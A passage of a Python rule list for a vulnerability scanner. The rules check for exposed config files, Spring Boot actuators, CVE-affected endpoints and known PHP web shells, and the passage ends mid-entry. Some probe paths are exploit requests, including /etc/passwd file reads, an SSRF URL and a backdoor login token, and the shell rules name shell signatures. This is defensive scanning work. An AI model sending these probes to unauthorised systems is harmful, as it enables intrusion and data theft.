        "id": 'springboot-logfile', "name": 'Detects Springboot Logfile Actuator',
        "severity": 'low', "path": '/logfile',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Detects Springboot Logfile Actuator (ported from nuclei template http/misconfiguration/springboot/springboot-logfile.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['springframework.web.HttpRequestMethodNotSupportedException', 'INFO'], 'condition': 'or'}],
    },
    {
        "id": 'springboot-loggers', "name": 'Springboot Loggers - Exposure',
        "severity": 'low', "path": '/loggers',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Springboot Loggers - Exposure (ported from nuclei template http/misconfiguration/springboot/springboot-loggers.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"levels"', '"configuredLevel"', '"effectiveLevel"'], 'condition': 'or'}],
    },
    {
        "id": 'vscode-mcp-json', "name": 'Visual Studio Code MCP Configuration ("mcp.json") Exposure',
        "severity": 'low', "path": '/mcp.json',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Visual Studio Code MCP Configuration ("mcp.json") Exposure (ported from nuclei template http/exposures/files/vscode-mcp-json.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"mcpServers": {', '"args":'], 'condition': 'or'}],
    },
    {
        "id": 'umbraco-miniprofiler-exposure', "name": 'Umbraco Mini Profiler - Exposure',
        "severity": 'low', "path": '/mini-profiler-resources/results',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Umbraco Mini Profiler - Exposure (ported from nuclei template http/misconfiguration/umbraco-miniprofiler-exposure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['StartupProfiler', 'var profiler =', '"DurationMilliseconds"'], 'condition': 'or'}],
    },
    {
        "id": 'npm-debug-log', "name": 'NPM Debug Log Disclosure',
        "severity": 'low', "path": '/npm-debug.log',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'NPM Debug Log Disclosure (ported from nuclei template http/exposures/logs/npm-debug-log.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['verbose cli', 'verbose stack'], 'condition': 'or'}],
    },
    {
        "id": 'oauth-credentials-json', "name": 'Oauth Credentials Json',
        "severity": 'low', "path": '/oauth-credentials.json',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Oauth Credentials Json (ported from nuclei template http/exposures/files/oauth-credentials-json.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"client_id":', '"client_secret":'], 'condition': 'or'}],
    },
    {
        "id": 'platformio-ini', "name": 'Platformio Config File Disclosure',
        "severity": 'low', "path": '/platformio.ini',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Platformio Config File Disclosure (ported from nuclei template http/exposures/configs/platformio-ini.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['[platformio]', 'platform =', 'board ='], 'condition': 'or'}],
    },
    {
        "id": 'prometheus-log', "name": 'Exposed Prometheus',
        "severity": 'low', "path": '/prometheus',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Exposed Prometheus (ported from nuclei template http/misconfiguration/prometheus/prometheus-log.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['gateway_request_total', 'logback_events_total'], 'condition': 'or'}],
    },
    {
        "id": 'protractor-config', "name": 'Protractor Configuration Exposure',
        "severity": 'low', "path": '/protractor.conf.js',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Protractor Configuration Exposure (ported from nuclei template http/exposures/configs/protractor-config.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['exports.config', 'capabilities:', 'application/javascript'], 'condition': 'or'}],
    },
    {
        "id": 'psalm-config', "name": 'Psalm Configuration Exposure - Detect',
        "severity": 'low', "path": '/psalm.xml',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Psalm Configuration Exposure - Detect (ported from nuclei template http/exposures/configs/psalm-config.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['<psalm', '<projectFiles', 'xmlns:xsi'], 'condition': 'or'}],
    },
    {
        "id": 'imageresizer-debug-exposure', "name": 'ImageResizer Debug - Information Exposure',
        "severity": 'low', "path": '/resizer.debug.ashx',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'ImageResizer Debug - Information Exposure (ported from nuclei template http/misconfiguration/imageresizer-debug-exposure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['ImageResizer.', 'Diagnostics', 'Configuration:', 'Registered plugins:'], 'condition': 'or'}],
    },
    {
        "id": 'springboot-sbom', "name": 'Spring Boot Actuator SBOM - Exposure',
        "severity": 'low', "path": '/sbom',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Spring Boot Actuator SBOM - Exposure (ported from nuclei template http/misconfiguration/springboot/springboot-sbom.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['application/vnd.spring-boot.actuator', 'application/vnd.spring-boot.actuator.v1+json', 'application/vnd.spring-boot.actuator.v2+json', 'application/vnd.spring-boot.actuator.v3+json', 'application/vnd.cyclonedx+json', 'application/spdx+json', 'application/vnd.syft+json'], 'condition': 'or'}],
    },
    {
        "id": 'python-setup-config', "name": 'Python Setup Configuration - Exposure',
        "severity": 'low', "path": '/setup.py',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Python Setup Configuration - Exposure (ported from nuclei template http/exposures/configs/python-setup-config.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['import os', 'find_packages', 'setup(', 'text/x-python'], 'condition': 'or'}],
    },
    {
        "id": 'sitecore-debug-page', "name": 'SiteCore Debug Page',
        "severity": 'low', "path": "/sitecore/'",
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'SiteCore Debug Page (ported from nuclei template http/misconfiguration/sitecore-debug-page.yaml)',
        "matchers": [{'type': 'status', 'status': [200, 404]}, {'type': 'word', 'part': 'all', 'words': ['extranet\\Anonymous'], 'condition': 'or'}],
    },
    {
        "id": 'drupal-directory-listing', "name": 'Drupal Directory Listing',
        "severity": 'low', "path": '/sites/',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Drupal Directory Listing (ported from nuclei template http/misconfiguration/drupal-directory-listing.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Index of /', 'Last modified', 'Parent Directory'], 'condition': 'or'}],
    },
    {
        "id": 'springboot-startup', "name": 'Springboot Actuator startup',
        "severity": 'low', "path": '/startup',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Springboot Actuator startup (ported from nuclei template http/misconfiguration/springboot/springboot-startup.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['springBootVersion', 'startTime', 'application/vnd.spring-boot.actuator', 'application/vnd.spring-boot.actuator.v1+json', 'application/vnd.spring-boot.actuator.v2+json', 'application/vnd.spring-boot.actuator.v3+json'], 'condition': 'or'}],
    },
    {
        "id": 'springboot-threaddump', "name": 'Detect Springboot Thread Dump page',
        "severity": 'low', "path": '/threaddump',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Detect Springboot Thread Dump page (ported from nuclei template http/misconfiguration/springboot/springboot-threaddump.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"threads":', '"threadName":', 'application/vnd.spring-boot.actuator', 'application/vnd.spring-boot.actuator.v2+json', 'application/vnd.spring-boot.actuator.v1+json'], 'condition': 'or'}],
    },
    {
        "id": 'token-json', "name": 'Token Json File Disclosure',
        "severity": 'low', "path": '/token.json',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Token Json File Disclosure (ported from nuclei template http/exposures/files/token-json.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"access_token":', '"token_type":'], 'condition': 'or'}],
    },
    {
        "id": 'ruijie-phpinfo', "name": 'Ruijie Phpinfo Configuration - Detect',
        "severity": 'low', "path": '/tool/view/phpinfo.view.php',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Ruijie Phpinfo Configuration - Detect (ported from nuclei template http/exposures/configs/ruijie-phpinfo.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['PHP Version', 'PHP Extension'], 'condition': 'or'}],
    },
    # ── Unauthenticated / anonymous access, nuclei templates added 2025-2026 ──
    # Generated by mine_unauth.py and passed through validate_rules.py decoys.
    # WordPress readme.txt version probes excluded on purpose (noise, not access).
    {
        "id": 'CVE-2026-18072', "name": 'Advanced Responsive Video Embedder 10.8.7/10.8.8 - Hardcoded Backdoor Authentica',
        "severity": 'critical', "path": '/?_wplogin=35fe7057ffed92ff7bc5a0b90f302a77fb5843ad6c972294d68da0b0553b3900',
        "matchers_condition": "and", "origin": "nuclei-unauth",
        "added": '2026-09-10',
        "description": 'Advanced Responsive Video Embedder 10.8.7/10.8.8 - Hardcoded Backdoor Authentication Bypass (ported from nuclei template http/cves/2026/CVE-2026-18072.yaml)',
        "matchers": [{'type': 'status', 'status': [200, 302]}, {'type': 'word', 'part': 'all', 'words': ['/wp-admin/'], 'condition': 'or'}],
    },
    {
        "id": 'CVE-2026-21445', "name": 'Langflow - Broken Access Control',
        "severity": 'critical', "path": '/api/v1/monitor/messages',
        "matchers_condition": "and", "origin": "nuclei-unauth",
        "added": '2026-03-25',
        "description": 'Langflow - Broken Access Control (ported from nuclei template http/cves/2026/CVE-2026-21445.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"text":', '"timestamp":'], 'condition': 'or'}],
    },
    {
        "id": 'CVE-2026-59774', "name": 'Gitea 1.22.1-1.27.0 - Unauthenticated Arbitrary File Read',
        "severity": 'critical', "path": '/api/v1/repos/search?limit=1',
        "matchers_condition": "and", "origin": "nuclei-unauth",
        "added": '2026-08-10',
        "description": 'Gitea 1.22.1-1.27.0 - Unauthenticated Arbitrary File Read (ported from nuclei template http/cves/2026/CVE-2026-59774.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['chroma language-bash'], 'condition': 'or'}],
    },
    {
        "id": 'CVE-2024-40711', "name": 'Veeam Backup & Replication - Unauthenticated',
        "severity": 'critical', "path": '/api/v1/serverinfo',
        "matchers_condition": "and", "origin": "nuclei-unauth",
        "added": '2025-09-24',
        "description": 'Veeam Backup & Replication - Unauthenticated (ported from nuclei template http/cves/2024/CVE-2024-40711.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"databaseVendor":', '"databaseContentVersion":'], 'condition': 'or'}],
    },
    {
        "id": 'CVE-2026-42281', "name": 'MagicMirror <= 2.35.0 - Server-Side Request Forgery',
        "severity": 'critical', "path": '/cors?url=http://127.0.0.1:8080/version',
        "matchers_condition": "and", "origin": "nuclei-unauth",
        "added": '2026-05-11',
        "description": 'MagicMirror <= 2.35.0 - Server-Side Request Forgery (ported from nuclei template http/cves/2026/CVE-2026-42281.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['MagicMirror'], 'condition': 'or'}],
    },
    {
        "id": 'CVE-2025-49001', "name": 'DataEase < 2.10.10 - JWT Authentication Bypass',
        "severity": 'critical', "path": '/de2api/user/info',
        "matchers_condition": "and", "origin": "nuclei-unauth",
        "added": '2026-05-18',
        "description": 'DataEase < 2.10.10 - JWT Authentication Bypass (ported from nuclei template http/cves/2025/CVE-2025-49001.yaml)',
        "matchers": [{'type': 'status', 'status': [200, 400]}, {'type': 'word', 'part': 'all', 'words': ['de-gateway-flag', 'hmacsha256', 'getWriter() has already been called'], 'condition': 'or'}],
    },
    {
        "id": 'CVE-2026-67208', "name": 'Juggle <= 1.6.0 - Unauthenticated Exposed H2 Database Console',
        "severity": 'critical', "path": '/h2-console/',
        "matchers_condition": "and", "origin": "nuclei-unauth",
        "added": '2026-08-08',
        "description": 'Juggle <= 1.6.0 - Unauthenticated Exposed H2 Database Console (ported from nuclei template http/cves/2026/CVE-2026-67208.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['<title>H2 Console</title>', 'login.jsp?jsessionid='], 'condition': 'or'}],
    },
    {
        "id": 'CVE-2023-49230', "name": 'Peplink Balance Two before 8.4.0 - Unauthenticated Config Upload',
        "severity": 'high', "path": '/cgi-bin/MANGA/index.cgi',
        "matchers_condition": "and", "origin": "nuclei-unauth",
        "added": '2025-07-08',
        "description": 'Peplink Balance Two before 8.4.0 - Unauthenticated Config Upload (ported from nuclei template http/cves/2023/CVE-2023-49230.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Peplink', '"status": "save_success"'], 'condition': 'or'}],
    },
    {
        "id": 'CVE-2025-55523', "name": 'Agent-Zero 0.8.0 - 0.9.4 - Arbitrary File Download',
        "severity": 'high', "path": '/download_work_dir_file?path=/etc/passwd',
        "matchers_condition": "and", "origin": "nuclei-unauth",
        "added": '2025-11-19',
        "description": 'Agent-Zero 0.8.0 - 0.9.4 - Arbitrary File Download (ported from nuclei template http/cves/2025/CVE-2025-55523.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['filename=passwd'], 'condition': 'or'}],
    },
    {
        "id": 'http-etcd-unauthenticated-raft', "name": 'etcd RAFT Unauthenticated API',
        "severity": 'high', "path": '/members',
        "matchers_condition": "and", "origin": "nuclei-unauth",
        "added": '2026-09-16',
        "description": 'etcd RAFT Unauthenticated API (ported from nuclei template http/misconfiguration/etcd-unauthenticated-raft.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['peerURLs', 'clientURLs'], 'condition': 'or'}],
    },
    {
        "id": 'CVE-2026-4020', "name": 'Gravity SMTP WordPress Plugin - Sensitive Information Exposure',
        "severity": 'high', "path": '/wp-json/gravitysmtp/v1/tests/mock-data?page=gravitysmtp-settings',
        "matchers_condition": "and", "origin": "nuclei-unauth",
        "added": '2026-03-31',
        "description": 'Gravity SMTP WordPress Plugin - Sensitive Information Exposure (ported from nuclei template http/cves/2026/CVE-2026-4020.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['gravitysmtp_admin_config', 'system_report_clipboard', 'feature_flags'], 'condition': 'or'}],
    },
    {
        "id": 'CVE-2025-1232', "name": 'Site Reviews < 7.2.5 - Unauthenticated Stored XSS',
        "severity": 'high', "path": '/wp-json/wp/v2/pages?per_page=100',
        "matchers_condition": "and", "origin": "nuclei-unauth",
        "added": '2026-02-09',
        "description": 'Site Reviews < 7.2.5 - Unauthenticated Stored XSS (ported from nuclei template http/cves/2025/CVE-2025-1232.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"success":true', 'javascript:alert(document.domain)'], 'condition': 'or'}],
    },
    {
        "id": 'CVE-2026-27796', "name": 'Homarr < 1.54.0 - Information Disclosure',
        "severity": 'medium', "path": '/api/trpc/integration.all',
        "matchers_condition": "and", "origin": "nuclei-unauth",
        "added": '2026-08-08',
        "description": 'Homarr < 1.54.0 - Information Disclosure (ported from nuclei template http/cves/2026/CVE-2026-27796.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"result":{"data":{"json":', '"kind":"', 'UNAUTHORIZED'], 'condition': 'or'}],
    },
    {
        "id": 'CVE-2026-6826', "name": 'Concrete CMS <9.5.1 - Unauthenticated File Usage Disclosure',
        "severity": 'medium', "path": '/ccm/system/dialogs/file/usage/1',
        "matchers_condition": "and", "origin": "nuclei-unauth",
        "added": '2026-08-09',
        "description": 'Concrete CMS <9.5.1 - Unauthenticated File Usage Disclosure (ported from nuclei template http/cves/2026/CVE-2026-6826.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['ccm-ui', 'Page ID', 'Handle', 'Location'], 'condition': 'or'}],
    },
    {
        "id": 'CVE-2024-30570', "name": 'Netgear R6850 - Information Disclosure',
        "severity": 'medium', "path": '/debuginfo.htm',
        "matchers_condition": "and", "origin": "nuclei-unauth",
        "added": '2025-03-26',
        "description": 'Netgear R6850 - Information Disclosure (ported from nuclei template http/cves/2024/CVE-2024-30570.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['<br>WAN connection type'], 'condition': 'or'}],
    },
    {
        "id": 'CVE-2026-29066', "name": 'TinaCMS - Path Traversal',
        "severity": 'medium', "path": '/etc/passwd',
        "matchers_condition": "and", "origin": "nuclei-unauth",
        "added": '2026-04-07',
        "description": 'TinaCMS - Path Traversal (ported from nuclei template http/cves/2026/CVE-2026-29066.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['tina-tailwind', 'root:x:0:0'], 'condition': 'or'}],
    },
    {
        "id": 'CVE-2026-8236', "name": 'Concrete CMS <9.5.1 - Unauthenticated File-Usage Internal Metadata Disclosure',
        "severity": 'medium', "path": '/index.php/ccm/system/dialogs/file/usage/1',
        "matchers_condition": "and", "origin": "nuclei-unauth",
        "added": '2026-08-15',
        "description": 'Concrete CMS <9.5.1 - Unauthenticated File-Usage Internal Metadata Disclosure (ported from nuclei template http/cves/2026/CVE-2026-8236.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['<td>Page ID</td>', 'class="ccm-ui"', '<td>Handle</td>'], 'condition': 'or'}],
    },
    {
        "id": 'CVE-2024-54764', "name": 'ipTIME A2004 - Unauthorized Access',
        "severity": 'medium', "path": '/login/hostinfo2.cgi',
        "matchers_condition": "and", "origin": "nuclei-unauth",
        "added": '2025-03-11',
        "description": 'ipTIME A2004 - Unauthorized Access (ported from nuclei template http/cves/2024/CVE-2024-54764.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['product_name=', 'system_type='], 'condition': 'or'}],
    },
    {
        "id": 'CVE-2025-58226', "name": 'WordPress 3D FlipBook Plugin <= 1.16.17 - Sensitive Information Exposure',
        "severity": 'medium', "path": '/wp-admin/admin-ajax.php?action=fb3d_send_posts',
        "matchers_condition": "and", "origin": "nuclei-unauth",
        "added": '2026-04-23',
        "description": 'WordPress 3D FlipBook Plugin <= 1.16.17 - Sensitive Information Exposure (ported from nuclei template http/cves/2025/CVE-2025-58226.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"code":', '"posts":', '"title":', '"post_type":"3d-flip-book"'], 'condition': 'or'}],
    },
    {
        "id": 'CVE-2024-13126', "name": 'WordPress Download Manager < 3.3.07 - Unauthenticated Data Exposure',
        "severity": 'medium', "path": '/wp-content/uploads/download-manager-files/',
        "matchers_condition": "and", "origin": "nuclei-unauth",
        "added": '2025-04-05',
        "description": 'WordPress Download Manager < 3.3.07 - Unauthenticated Data Exposure (ported from nuclei template http/cves/2024/CVE-2024-13126.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Index of /wp-content/uploads/download-', 'Last modified'], 'condition': 'or'}],
    },
    {
        "id": 'CVE-2026-13153', "name": 'Essential Blocks < 6.4.0 - Information Disclosure',
        "severity": 'medium', "path": '/wp-json/essential-blocks/v1/products?per_page=20',
        "matchers_condition": "and", "origin": "nuclei-unauth",
        "added": '2026-09-11',
        "description": 'Essential Blocks < 6.4.0 - Information Disclosure (ported from nuclei template http/cves/2026/CVE-2026-13153.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"sold_count":', '"title"'], 'condition': 'or'}],
    },
    {
        "id": 'CVE-2026-0717', "name": 'LottieFiles for Gutenberg <= 3.0.0 - Unauthenticated Settings Disclosure',
        "severity": 'medium', "path": '/wp-json/lottiefiles/v1/settings/',
        "matchers_condition": "and", "origin": "nuclei-unauth",
        "added": '2026-08-15',
        "description": 'LottieFiles for Gutenberg <= 3.0.0 - Unauthenticated Settings Disclosure (ported from nuclei template http/cves/2026/CVE-2026-0717.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['is_block_logged_in'], 'condition': 'or'}],
    },
    {
        "id": 'CVE-2024-45591', "name": 'XWiki Platform - Unauthorized Document History Access',
        "severity": 'medium', "path": '/xwiki/rest/wikis/xwiki/spaces/Main/pages/WebHome/history',
        "matchers_condition": "and", "origin": "nuclei-unauth",
        "added": '2025-02-11',
        "description": 'XWiki Platform - Unauthorized Document History Access (ported from nuclei template http/cves/2024/CVE-2024-45591.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['historySummary', 'pageId', 'comment'], 'condition': 'or'}],
    },

    # ══ Web shell / backdoor presence + unauthenticated exposure batch ══
    # Detection only: each rule is a GET plus a response signature. None of
    # them sends a payload, interacts with a shell, or executes anything on
    # the target. A hit on a webshell rule is an incident, not a finding.

    {
        "id": 'webshell-c99', "name": 'C99 Web Shell Present',
        "severity": 'critical', "path": '/c99.php',
        "matchers_condition": 'and', "origin": 'kumo-webshell',
        "description": 'C99 Web Shell Present. A web shell at this path means the host is already compromised: treat it as an active incident, not a finding to schedule.',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'body', 'words': ['c99shell', '!C99Shell', 'c99madshell'], 'condition': 'or'}],
    },
    {
        "id": 'webshell-c99-alt', "name": 'C99 Web Shell Present (alt path)',
        "severity": 'critical', "path": '/images/c99.php',
        "matchers_condition": 'and', "origin": 'kumo-webshell',
        "description": 'C99 Web Shell Present (alt path). A web shell at this path means the host is already compromised: treat it as an active incident, not a finding to schedule.',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'body', 'words': ['c99shell', '!C99Shell', 'c99madshell'], 'condition': 'or'}],
    },
    {
        "id": 'webshell-r57', "name": 'R57 Web Shell Present',
        "severity": 'critical', "path": '/r57.php',
        "matchers_condition": 'and', "origin": 'kumo-webshell',
        "description": 'R57 Web Shell Present. A web shell at this path means the host is already compromised: treat it as an active incident, not a finding to schedule.',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'body', 'words': ['r57shell', 'r57 shell', 'RusH security team'], 'condition': 'or'}],
    },
    {
        "id": 'webshell-wso', "name": 'WSO Web Shell Present',
        "severity": 'critical', "path": '/wso.php',
        "matchers_condition": 'and', "origin": 'kumo-webshell',
        "description": 'WSO Web Shell Present. A web shell at this path means the host is already compromised: treat it as an active incident, not a finding to schedule.',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'body', 'words': ['Web Shell by oRb', 'wsoEx', 'wso_ex', 'WSOsetcookie'], 'condition': 'or'}],
    },
    {
        "id": 'webshell-wso-upload', "name": 'WSO Web Shell Present (uploads)',
        "severity": 'critical', "path": '/wp-content/uploads/wso.php',
        "matchers_condition": 'and', "origin": 'kumo-webshell',
        "description": 'WSO Web Shell Present (uploads). A web shell at this path means the host is already compromised: treat it as an active incident, not a finding to schedule.',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'body', 'words': ['Web Shell by oRb', 'wsoEx', 'WSOsetcookie'], 'condition': 'or'}],
    },
    {
        "id": 'webshell-b374k', "name": 'b374k Web Shell Present',
        "severity": 'critical', "path": '/b374k.php',
        "matchers_condition": 'and', "origin": 'kumo-webshell',
        "description": 'b374k Web Shell Present. A web shell at this path means the host is already compromised: treat it as an active incident, not a finding to schedule.',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'body', 'words': ['b374k', 'b374k shell', 'b374k/'], 'condition': 'or'}],
    },
    {
        "id": 'webshell-filesman', "name": 'FilesMan Web Shell Present',
        "severity": 'critical', "path": '/filesman.php',
        "matchers_condition": 'and', "origin": 'kumo-webshell',
        "description": 'FilesMan Web Shell Present. A web shell at this path means the host is already compromised: treat it as an active incident, not a finding to schedule.',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'body', 'words': ['FilesMan', 'Files Man', 'filesMan'], 'condition': 'or'}],
    },
    {
        "id": 'webshell-indoxploit', "name": 'IndoXploit Web Shell Present',
        "severity": 'critical', "path": '/idx.php',
        "matchers_condition": 'and', "origin": 'kumo-webshell',
        "description": 'IndoXploit Web Shell Present. A web shell at this path means the host is already compromised: treat it as an active incident, not a finding to schedule.',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'body', 'words': ['IndoXploit', 'indoxploit', 'IDX Shell'], 'condition': 'or'}],
    },
    {
        "id": 'webshell-alfa', "name": 'ALFA TEaM Web Shell Present',
        "severity": 'critical', "path": '/alfa.php',
        "matchers_condition": 'and', "origin": 'kumo-webshell',
        "description": 'ALFA TEaM Web Shell Present. A web shell at this path means the host is already compromised: treat it as an active incident, not a finding to schedule.',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'body', 'words': ['ALFA TEaM', 'AlfaShell', 'alfa_', 'ALFA DATA'], 'condition': 'or'}],
    },
    {
        "id": 'webshell-alfa-data', "name": 'ALFA Shell Data Directory Present',
        "severity": 'critical', "path": '/wp-includes/ALFA_DATA/',
        "matchers_condition": 'and', "origin": 'kumo-webshell',
        "description": 'ALFA Shell Data Directory Present. A web shell at this path means the host is already compromised: treat it as an active incident, not a finding to schedule.',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'body', 'words': ['ALFA_DATA', 'alfacgiapi', 'ALFA TEaM'], 'condition': 'or'}],
    },
    {
        "id": 'webshell-p0wny', "name": 'p0wny Web Shell Present',
        "severity": 'critical', "path": '/p0wny.php',
        "matchers_condition": 'and', "origin": 'kumo-webshell',
        "description": 'p0wny Web Shell Present. A web shell at this path means the host is already compromised: treat it as an active incident, not a finding to schedule.',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'body', 'words': ['p0wny@shell', 'p0wny-shell', 'p0wny'], 'condition': 'or'}],
    },
    {
        "id": 'webshell-mini', "name": 'Mini Shell Present',
        "severity": 'critical', "path": '/mini.php',
        "matchers_condition": 'and', "origin": 'kumo-webshell',
        "description": 'Mini Shell Present. A web shell at this path means the host is already compromised: treat it as an active incident, not a finding to schedule.',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'body', 'words': ['Mini Shell', 'MiniShell', 'mini shell by'], 'condition': 'or'}],
    },
    {
        "id": 'webshell-marijuana', "name": 'Marijuana Web Shell Present',
        "severity": 'critical', "path": '/marijuana.php',
        "matchers_condition": 'and', "origin": 'kumo-webshell',
        "description": 'Marijuana Web Shell Present. A web shell at this path means the host is already compromised: treat it as an active incident, not a finding to schedule.',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'body', 'words': ['Marijuana Shell', 'marijuana.php', 'MARIJUANA'], 'condition': 'or'}],
    },
    {
        "id": 'webshell-priv8', "name": 'Priv8 Web Shell Present',
        "severity": 'critical', "path": '/priv8.php',
        "matchers_condition": 'and', "origin": 'kumo-webshell',
        "description": 'Priv8 Web Shell Present. A web shell at this path means the host is already compromised: treat it as an active incident, not a finding to schedule.',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'body', 'words': ['Priv8 Shell', 'priv8 tools', 'PRIV8'], 'condition': 'or'}],
    },
    {
        "id": 'webshell-generic-shell-php', "name": 'Generic PHP Web Shell Present',
        "severity": 'critical', "path": '/shell.php',
        "matchers_condition": 'and', "origin": 'kumo-webshell',
        "description": 'Generic PHP Web Shell Present. A web shell at this path means the host is already compromised: treat it as an active incident, not a finding to schedule.',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'body', 'words': ['Web Shell by', 'Shell by oRb', 'c99shell', 'r57shell', 'b374k', 'IndoXploit', 'ALFA TEaM', 'p0wny@shell', 'FilesMan'], 'condition': 'or'}],
    },
    {
        "id": 'webshell-generic-uploads', "name": 'Generic PHP Web Shell in uploads',
        "severity": 'critical', "path": '/wp-content/uploads/shell.php',
        "matchers_condition": 'and', "origin": 'kumo-webshell',
        "description": 'Generic PHP Web Shell in uploads. A web shell at this path means the host is already compromised: treat it as an active incident, not a finding to schedule.',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'body', 'words': ['Web Shell by', 'c99shell', 'r57shell', 'b374k', 'IndoXploit', 'ALFA TEaM', 'p0wny@shell', 'FilesMan'], 'condition': 'or'}],
    },
    {
        "id": 'webshell-cmd-php', "name": 'Command-execution Shell Present',
        "severity": 'critical', "path": '/cmd.php',
        "matchers_condition": 'and', "origin": 'kumo-webshell',
        "description": 'Command-execution Shell Present. A web shell at this path means the host is already compromised: treat it as an active incident, not a finding to schedule.',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'body', 'words': ['execute command', 'Command execute', 'cmd_output', 'shell_exec('], 'condition': 'or'}],
    },
    {
        "id": 'webshell-phpshell', "name": 'PHP-Shell Console Present',
        "severity": 'critical', "path": '/phpshell.php',
        "matchers_condition": 'and', "origin": 'kumo-webshell',
